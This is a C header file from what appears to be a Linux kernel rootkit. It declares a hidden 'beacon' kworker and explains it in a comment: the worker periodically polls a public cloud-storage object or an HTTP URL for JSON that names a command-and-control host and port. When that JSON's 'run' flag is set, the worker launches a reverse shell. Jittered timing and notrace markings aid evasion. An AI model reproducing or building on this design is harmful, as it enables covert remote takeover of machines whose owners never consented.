#ifndef BEACON_H
#define BEACON_H

/* Dead-drop pull: every ~INTERVAL a hidden kworker fetches a URL (a public
 * object in a Cloud Storage bucket by default:
 *   https://storage.googleapis.com/<beacon_bucket>/<beacon_object>?t=<jiffies>
 * or any plain HTTP URL) and reads a small JSON:
 *   {"ip":"1.2.3.4","host":"x.tunnl.gg","port":4444,"run":true}
 * from it.  The result updates dyn_srv_* (so the C2 can move with no recompile)
 * and, if "run" is true, launches the reverse shell.  "run" is one-shot: it
 * must be re-set to true in the JSON to fire again.  Deleting the object,
 * an empty body, an invalid JSON ("run" missing/false) or a failed pull
 * re-arm the trigger and leave it waiting for the next valid run:true.
 * Optional "min"/"jitter" (minutes) override the pull cadence at runtime and
 * are sticky: a later JSON without them (or {}) keeps the last value; the
 * loader params beacon_min/beacon_jitter are only the initial values. */
#define BEACON_URL_MAX      256
#define BEACON_DEFAULT_MIN  30   /* minutes between pulls (30..180 window) */
#define BEACON_JITTER_MAX   150  /* random extra minutes */

notrace int  beacon_init(void);
notrace void beacon_exit(void);

#endif
